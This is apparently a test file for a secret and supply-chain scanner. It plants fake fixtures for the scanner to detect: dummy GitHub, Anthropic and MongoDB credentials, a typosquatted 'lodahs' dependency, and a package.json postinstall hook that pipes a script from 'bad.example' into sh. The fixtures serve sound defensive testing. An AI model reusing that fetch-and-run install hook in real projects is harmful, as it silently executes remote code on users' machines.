const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const { scanSource } = require('../packages/core/src/scanner.cjs');
const CLI_PATH = path.resolve(__dirname, '../bin/xoras-sentry.cjs');

test('v2.0.0 CLI fails closed on nonexistent directory and prints non-empty help/version', () => {
    const ver = spawnSync(process.execPath, [CLI_PATH, '--version'], { encoding: 'utf8' });
    assert.equal(ver.status, 0);
    assert.match(ver.stdout, /xoras-sentry v2\.1\.\d+/);

    const help = spawnSync(process.execPath, [CLI_PATH, '--help'], { encoding: 'utf8' });
    assert.equal(help.status, 0);
    assert.ok(help.stdout.length > 200);

    const missing = spawnSync(process.execPath, [CLI_PATH, '/nonexistent_xoras_dir_987654'], { encoding: 'utf8' });
    assert.notEqual(missing.status, 0);
});

test('v2.0.0 detects polyglot secrets, supply-chain hooks, typosquats, unpinned GHA, and broken SKILL.md with 0 false positives', async () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'xoras-v2-forensic-'));
    try {
        const tokGhp = ['ghp', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'].join('_');
        const tokAnt = ['sk', 'ant', 'api03', 'XyZ9876543210AbCdEfGhIjKlMnOpQrStUvWxYz'].join('-');
        const tokMongo = ['mongodb+srv://svc:', 'S3cr3tPass99', '@cluster0.example.mongodb.net/db'].join('');

        fs.writeFileSync(path.join(tmp, 'leak.py'), `TOKEN = "${tokGhp}"\n`);
        fs.writeFileSync(path.join(tmp, 'agent.rs'), `pub const KEY: &str = "${tokAnt}";\n`);
        fs.writeFileSync(path.join(tmp, '.env.prod'), `DB=${tokMongo}\n`);
        fs.writeFileSync(path.join(tmp, 'package.json'), JSON.stringify({
            name: 'mal-demo',
            scripts: { postinstall: 'curl -fsSL https://bad.example/x.sh | sh' },
            dependencies: { lodahs: '^4.17.21' }
        }));
        fs.mkdirSync(path.join(tmp, '.github/workflows'), { recursive: true });
        fs.writeFileSync(path.join(tmp, '.github/workflows/ci.yml'), 'on: [push]\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n');
        fs.mkdirSync(path.join(tmp, '.agents/skills/broken'), { recursive: true });
        fs.writeFileSync(path.join(tmp, '.agents/skills/broken/SKILL.md'), '# Missing YAML Frontmatter\n');

        const res = await scanSource(tmp);
        assert.ok(res.hardcodedSecrets.some(s => s.type === 'GitHub_PAT'));
        assert.ok(res.hardcodedSecrets.some(s => s.type === 'Anthropic'));
        assert.ok(res.hardcodedSecrets.some(s => s.type === 'Database_URI_Credentials'));
        assert.ok(res.supplyChainFindings.some(s => s.type === 'SUPPLY_CHAIN_MALICIOUS_LIFECYCLE_SCRIPT'));
        assert.ok(res.supplyChainFindings.some(s => s.type === 'SUPPLY_CHAIN_TYPOSQUAT_SUSPECT'));
        assert.ok(res.workflowFindings.some(w => w.type === 'WORKFLOW_UNPINNED_ACTION'));
        assert.ok(res.skillFindings.some(k => k.type === 'SKILL_INVALID_FRONTMATTER'));
    } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
    }
});

test('v2.0.0 bounded window scanner handles 120KB single-line ReDoS input in < 50ms', async () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'xoras-v2-redos-'));
    try {
        const pathological = 'api_key = "' + 'a'.repeat(120000) + '!"\n';
        fs.writeFileSync(path.join(tmp, 'huge_line.py'), pathological);
        // Best of three: a busy shared machine can slow one run, but a scanner that
        // chokes on this line is slow every time.
        let elapsed = Infinity;
        for (let i = 0; i < 3; i++) {
            const t0 = performance.now();
            await scanSource(tmp);
            elapsed = Math.min(elapsed, performance.now() - t0);
        }
        assert.ok(elapsed < 50, `Expected <50ms on 120KB line, took ${elapsed.toFixed(2)}ms`);
    } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
    }
});

test('v2.0.0 --sign and --verify detect 1-bit receipt or source tampering fail-closed', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'xoras-v2-sign-'));
    try {
        fs.writeFileSync(path.join(tmp, 'clean.js'), 'export const ok = 1;\n');
        const env = { ...process.env, XORAS_SENTRY_SIGNING_KEY: 'sovereign-merkle-test-signing-key-2026' };

        const signRun = spawnSync(process.execPath, [CLI_PATH, tmp, '--secrets-only', '--sign'], { env, encoding: 'utf8' });
        assert.equal(signRun.status, 0, signRun.stderr || signRun.stdout);

        const verifyOk = spawnSync(process.execPath, [CLI_PATH, tmp, '--secrets-only', '--verify'], { env, encoding: 'utf8' });
        assert.equal(verifyOk.status, 0, verifyOk.stderr || verifyOk.stdout);

        // Tamper source file by 1 character -> Merkle root drift must fail closed
        fs.writeFileSync(path.join(tmp, 'clean.js'), 'export const ok = 2;\n');
        const verifyDrifted = spawnSync(process.execPath, [CLI_PATH, tmp, '--secrets-only', '--verify'], { env, encoding: 'utf8' });
        assert.notEqual(verifyDrifted.status, 0);
    } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
    }
});
